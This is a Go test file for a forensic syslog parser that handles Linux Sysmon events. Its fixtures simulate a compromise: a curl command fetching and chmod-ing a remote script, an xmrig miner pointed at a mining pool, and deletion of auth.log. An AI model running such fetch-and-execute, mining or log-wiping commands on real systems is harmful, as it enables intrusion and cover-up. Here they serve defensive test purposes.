package syslog

import (
	"context"
	"errors"
	"fmt"
	"strings"
	"testing"
	"time"

	"tracefall/internal/model"
	"tracefall/internal/parsers"
)

func TestParse_LinuxSysmonEvents(t *testing.T) {
	body := strings.Join([]string{
		`Nov 22 04:15:30 srv01 sysmon[1200]: <Event><System><Provider Name="Linux-Sysmon" Guid="{ff032593-a8d3-4f13-b0d6-01fc615a0f97}"/><EventID>1</EventID><Version>5</Version><TimeCreated SystemTime="2022-11-22T04:15:30.123456000Z"/><EventRecordID>101</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>app-srv01</Computer></System><EventData><Data Name="UtcTime">2022-11-22 04:15:30.123</Data><Data Name="ProcessId">5678</Data><Data Name="Image">/usr/bin/curl</Data><Data Name="CommandLine">curl -s http://198.51.100.5/x.sh &amp;&amp; chmod +x x.sh</Data><Data Name="CurrentDirectory">/tmp</Data><Data Name="User">root</Data><Data Name="Hashes">SHA256=deadbeef</Data><Data Name="ParentProcessId">5600</Data><Data Name="ParentImage">/bin/bash</Data><Data Name="ParentCommandLine">/bin/bash -i</Data></EventData></Event>`,
		`Nov 22 04:15:31 srv01 sysmon[1200]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>3</EventID><TimeCreated SystemTime="2022-11-22T04:15:31.000000000Z"/><EventRecordID>102</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>app-srv01</Computer></System><EventData><Data Name="ProcessId">5678</Data><Data Name="Image">/usr/bin/curl</Data><Data Name="User">root</Data><Data Name="Protocol">tcp</Data><Data Name="SourceIp">10.0.0.5</Data><Data Name="SourcePort">49152</Data><Data Name="DestinationIp">198.51.100.5</Data><Data Name="DestinationPort">8080</Data><Data Name="DestinationHostname">-</Data></EventData></Event>`,
		`Nov 22 04:15:32 srv01 sysmon[1200]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>11</EventID><TimeCreated SystemTime="2022-11-22T04:15:32.500000000Z"/><EventRecordID>103</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>app-srv01</Computer></System><EventData><Data Name="ProcessId">5678</Data><Data Name="Image">/usr/bin/curl</Data><Data Name="User">root</Data><Data Name="TargetFilename">/tmp/.cache/xmrig</Data></EventData></Event>`,
		`Nov 22 04:15:33 srv01 sysmon[1200]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>23</EventID><TimeCreated SystemTime="2022-11-22T04:15:33.000000000Z"/><EventRecordID>104</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>app-srv01</Computer></System><EventData><Data Name="ProcessId">5690</Data><Data Name="Image">/bin/rm</Data><Data Name="User">root</Data><Data Name="TargetFilename">/var/log/auth.log</Data><Data Name="Hashes">SHA256=cafebabe</Data></EventData></Event>`,
		`Nov 22 04:15:34 srv01 sysmon[1200]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>9</EventID><TimeCreated SystemTime="2022-11-22T04:15:34.000000000Z"/><EventRecordID>105</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>app-srv01</Computer></System><EventData><Data Name="ProcessId">5700</Data><Data Name="Image">/usr/bin/dd</Data><Data Name="Device">/dev/sda1</Data></EventData></Event>`,
		`Nov 22 04:15:35 srv01 sysmon[1200]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>16</EventID><TimeCreated SystemTime="2022-11-22T04:15:35.000000000Z"/><EventRecordID>106</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>app-srv01</Computer></System><EventData><Data Name="Configuration">/opt/sysmon/config.xml</Data><Data Name="ConfigurationFileHash">SHA256=123456</Data></EventData></Event>`,
		`Nov 22 04:15:36 srv01 sysmon[1200]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>5</EventID><TimeCreated SystemTime="2022-11-22T04:15:36.000000000Z"/><EventRecordID>107</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>app-srv01</Computer></System><EventData><Data Name="ProcessId">5678</Data><Data Name="Image">/usr/bin/curl</Data></EventData></Event>`,
		`Nov 22 04:15:37 srv01 sysmon[1200]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>4</EventID><TimeCreated SystemTime="2022-11-22T04:15:37.000000000Z"/><EventRecordID>108</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>app-srv01</Computer></System><EventData><Data Name="State">Started</Data></EventData></Event>`,
	}, "\n") + "\n"

	res := parseText(t, "syslog", body)
	if len(res.Events) != 6 {
		t.Fatalf("events = %d, want 6 (EID 1,3,11,23,9,16; EID 4 and 5 skipped)", len(res.Events))
	}

	// EID 1: ProcessCreate
	e0 := res.Events[0]
	wantTS := time.Date(2022, 11, 22, 4, 15, 30, 123456000, time.UTC)
	if e0.EventType != model.EventProcessCreate || !e0.Timestamp.Equal(wantTS) || e0.Extra["timestamp_known"] != "true" {
		t.Errorf("EID 1 type/ts = %+v", e0)
	}
	if _, hasPartial := e0.Extra["timestamp_partial"]; hasPartial {
		t.Error("Sysmon event with UTC SystemTime must not keep timestamp_partial")
	}
	if e0.Host != "APP-SRV01" || e0.ProcessName != "curl" || e0.FilePath != "/usr/bin/curl" || e0.ParentProcessName != "bash" || e0.PID != 5678 || e0.PPID != 5600 || e0.User != "root" {
		t.Errorf("EID 1 fields = %+v", e0)
	}
	if e0.CommandLine != "curl -s http://198.51.100.5/x.sh && chmod +x x.sh" {
		t.Errorf("EID 1 command line XML unescape failed: %q", e0.CommandLine)
	}
	if e0.Extra["parent_command_line"] != "/bin/bash -i" || e0.Extra["current_directory"] != "/tmp" || e0.Extra["hashes"] != "SHA256=deadbeef" || e0.Extra["sysmon_event_id"] != "1" || e0.Extra["channel"] != "Linux-Sysmon/Operational" || e0.Extra["event_record_id"] != "101" {
		t.Errorf("EID 1 extra = %v", e0.Extra)
	}

	// EID 3: NetworkConnect
	e1 := res.Events[1]
	if e1.EventType != model.EventNetworkConnection || e1.ProcessName != "curl" || e1.PID != 5678 || e1.NetworkSource != "10.0.0.5" || e1.NetworkDest != "198.51.100.5" || e1.NetworkDestPort != 8080 || e1.Extra["protocol"] != "tcp" || e1.Extra["source_port"] != "49152" || e1.Extra["sysmon_event_id"] != "3" {
		t.Errorf("EID 3 = %+v", e1)
	}

	// EID 11: FileCreate
	e2 := res.Events[2]
	if e2.EventType != model.EventFileCreate || e2.ProcessName != "curl" || e2.PID != 5678 || e2.FilePath != "/tmp/.cache/xmrig" || e2.Extra["sysmon_event_id"] != "11" {
		t.Errorf("EID 11 = %+v", e2)
	}

	// EID 23: FileDelete
	e3 := res.Events[3]
	if e3.EventType != model.EventFileDelete || e3.ProcessName != "rm" || e3.PID != 5690 || e3.FilePath != "/var/log/auth.log" || e3.Extra["sysmon_event_id"] != "23" {
		t.Errorf("EID 23 = %+v", e3)
	}

	// EID 9: RawAccessRead
	e4 := res.Events[4]
	if e4.EventType != model.EventServiceMessage || e4.Extra["category"] != "sysmon_raw_access_read" || e4.Extra["sysmon_event_id"] != "9" || e4.FilePath != "/dev/sda1" {
		t.Errorf("EID 9 = %+v", e4)
	}

	// EID 16: ConfigChange
	e5 := res.Events[5]
	if e5.EventType != model.EventServiceMessage || e5.Extra["category"] != "sysmon_config_change" || e5.Extra["sysmon_event_id"] != "16" || e5.FilePath != "/opt/sysmon/config.xml" {
		t.Errorf("EID 16 = %+v", e5)
	}
}

func TestParseStream_SysmonPriorityCapRetainsHighValueEvents(t *testing.T) {
	oldThresh := sysmonPriorityThreshold
	sysmonPriorityThreshold = 3
	defer func() { sysmonPriorityThreshold = oldThresh }()

	var sb strings.Builder
	// 3 initial routine EID 11 events reach the priority threshold.
	for i := 0; i < 3; i++ {
		fmt.Fprintf(&sb, `Nov 22 04:15:%02d srv01 sysmon[1]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>11</EventID><TimeCreated SystemTime="2022-11-22T04:15:%02dZ"/><EventRecordID>%d</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>srv01</Computer></System><EventData><Data Name="ProcessId">10</Data><Data Name="Image">/usr/bin/systemd</Data><Data Name="TargetFilename">/run/systemd/unit-%d</Data></EventData></Event>`+"\n", i, i, i+1, i)
	}
	// After threshold: routine /proc and /var/cache EID 11/23 MUST be dropped.
	for i := 0; i < 5; i++ {
		fmt.Fprintf(&sb, `Nov 22 04:16:%02d srv01 sysmon[1]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>11</EventID><TimeCreated SystemTime="2022-11-22T04:16:%02dZ"/><EventRecordID>%d</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>srv01</Computer></System><EventData><Data Name="ProcessId">11</Data><Data Name="Image">/usr/bin/apt</Data><Data Name="TargetFilename">/var/cache/apt/pkg-%d</Data></EventData></Event>`+"\n", i, i, 10+i, i)
		fmt.Fprintf(&sb, `Nov 22 04:16:%02d srv01 sysmon[1]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>23</EventID><TimeCreated SystemTime="2022-11-22T04:16:%02dZ"/><EventRecordID>%d</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>srv01</Computer></System><EventData><Data Name="ProcessId">11</Data><Data Name="Image">/usr/bin/ps</Data><Data Name="TargetFilename">/proc/1234/fd/%d</Data></EventData></Event>`+"\n", i, i, 20+i, i)
	}
	// After threshold: high-value EID 1, EID 3, and interesting EID 11 (/tmp/.hidden/drop.sh) MUST survive!
	sb.WriteString(`Nov 22 04:17:01 srv01 sysmon[1]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>1</EventID><TimeCreated SystemTime="2022-11-22T04:17:01Z"/><EventRecordID>100</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>srv01</Computer></System><EventData><Data Name="ProcessId">900</Data><Data Name="Image">/tmp/.hidden/xmrig</Data><Data Name="CommandLine">/tmp/.hidden/xmrig -o stratum+tcp://pool.example:3333</Data></EventData></Event>` + "\n")
	sb.WriteString(`Nov 22 04:17:02 srv01 sysmon[1]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>3</EventID><TimeCreated SystemTime="2022-11-22T04:17:02Z"/><EventRecordID>101</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>srv01</Computer></System><EventData><Data Name="ProcessId">900</Data><Data Name="Image">/tmp/.hidden/xmrig</Data><Data Name="SourceIp">10.0.0.5</Data><Data Name="DestinationIp">203.0.113.8</Data><Data Name="DestinationPort">3333</Data></EventData></Event>` + "\n")
	sb.WriteString(`Nov 22 04:17:03 srv01 sysmon[1]: <Event><System><Provider Name="Linux-Sysmon"/><EventID>11</EventID><TimeCreated SystemTime="2022-11-22T04:17:03Z"/><EventRecordID>102</EventRecordID><Channel>Linux-Sysmon/Operational</Channel><Computer>srv01</Computer></System><EventData><Data Name="ProcessId">900</Data><Data Name="Image">/bin/bash</Data><Data Name="TargetFilename">/usr/share/.hidden/run.sh</Data></EventData></Event>` + "\n")

	path := writeLog(t, "syslog", sb.String())
	res, err := New().Parse(path)
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Events) != 6 {
		t.Fatalf("events = %d, want 6 (3 pre-cap + EID 1 + EID 3 + interesting EID 11)", len(res.Events))
	}
	if res.Coverage == nil || res.Coverage.Unmapped != 10 {
		t.Errorf("coverage = %+v, want Unmapped=10", res.Coverage)
	}
	if !strings.Contains(strings.Join(res.Coverage.Notes, " "), "forensic priority cap") {
		t.Errorf("expected priority cap note in coverage: %v", res.Coverage.Notes)
	}
}

func TestParseStream_CancellationSinkErrorAndLongLine(t *testing.T) {
	var sb strings.Builder
	for i := 0; i < 600; i++ {
		fmt.Fprintf(&sb, "Mar 21 16:25:%02d host01 CRON[%d]: (root) CMD (/usr/bin/true %d)\n", i%60, 1000+i, i)
	}
	path := writeLog(t, "syslog", sb.String())

	// Sink error stops parsing without reading remaining batches.
	stopErr := errors.New("stop early")
	calls := 0
	cov, err := New().ParseStream(context.Background(), path, parsers.ParseContext{}, func(batch parsers.ParseResult) error {
		calls++
		return stopErr
	})
	if !errors.Is(err, stopErr) || calls != 1 || cov == nil {
		t.Fatalf("sink error propagation failed: err=%v calls=%d cov=%+v", err, calls, cov)
	}

	// Cancelled context stops cleanly.
	ctx, cancel := context.WithCancel(context.Background())
	cancel()
	cov, err = New().ParseStream(ctx, path, parsers.ParseContext{}, func(parsers.ParseResult) error {
		t.Fatal("sink called on cancelled context")
		return nil
	})
	if !errors.Is(err, context.Canceled) || cov == nil || !cov.LimitReached {
		t.Fatalf("cancel failed: err=%v cov=%+v", err, cov)
	}

	// Long line (>1 MiB) is skipped safely and subsequent lines still parse.
	huge := "Mar 21 16:25:01 host01 CRON[1]: (root) CMD (" + strings.Repeat("a", maxLineBytes+64) + ")\n"
	okLine := "Mar 21 16:25:02 host01 CRON[2]: (root) CMD (/usr/bin/id)\n"
	res, err := New().Parse(writeLog(t, "syslog", huge+okLine))
	if err != nil {
		t.Fatal(err)
	}
	if len(res.Events) != 1 || res.Events[0].CommandLine != "/usr/bin/id" || res.Events[0].SourceReference != "line:2" {
		t.Fatalf("after oversized line got %+v", res.Events)
	}

	// Verify isolate_stream coverage invariants on mixed BSD (undated) + Sysmon (dated) syslog.
	mixed := strings.Join([]string{
		"Mar 21 16:25:01 host01 CRON[100]: (root) CMD (/usr/bin/id)",
		"Mar 21 16:25:02 host01 systemd[1]: Started routine unit.",
		`Mar 21 16:25:03 host01 sysmon: <Event><System><Provider Name="Linux-Sysmon"/><EventID>1</EventID><TimeCreated SystemTime="2024-03-21T16:25:03.000000000Z"/><Channel>Linux-Sysmon/Operational</Channel><Computer>host01</Computer></System><EventData><Data Name="ProcessId">42</Data><Data Name="ParentProcessId">1</Data><Data Name="Image">/usr/bin/id</Data><Data Name="CommandLine">id</Data><Data Name="User">root</Data></EventData></Event>`,
	}, "\n") + "\n"
	mixedPath := writeLog(t, "syslog", mixed)
	received, undated := 0, 0
	cov, err = New().ParseStream(context.Background(), mixedPath, parsers.ParseContext{}, func(batch parsers.ParseResult) error {
		for _, ev := range batch.Events {
			received++
			if ev.Timestamp.IsZero() {
				undated++
			}
		}
		return nil
	})
	if err != nil {
		t.Fatalf("mixed ParseStream: %v", err)
	}
	if cov.Mapped != received || cov.Undated != undated || cov.Unmapped != cov.RecordsRead-cov.Mapped {
		t.Fatalf("stream coverage invariant violated: received=%d undated=%d cov=%+v", received, undated, cov)
	}
}
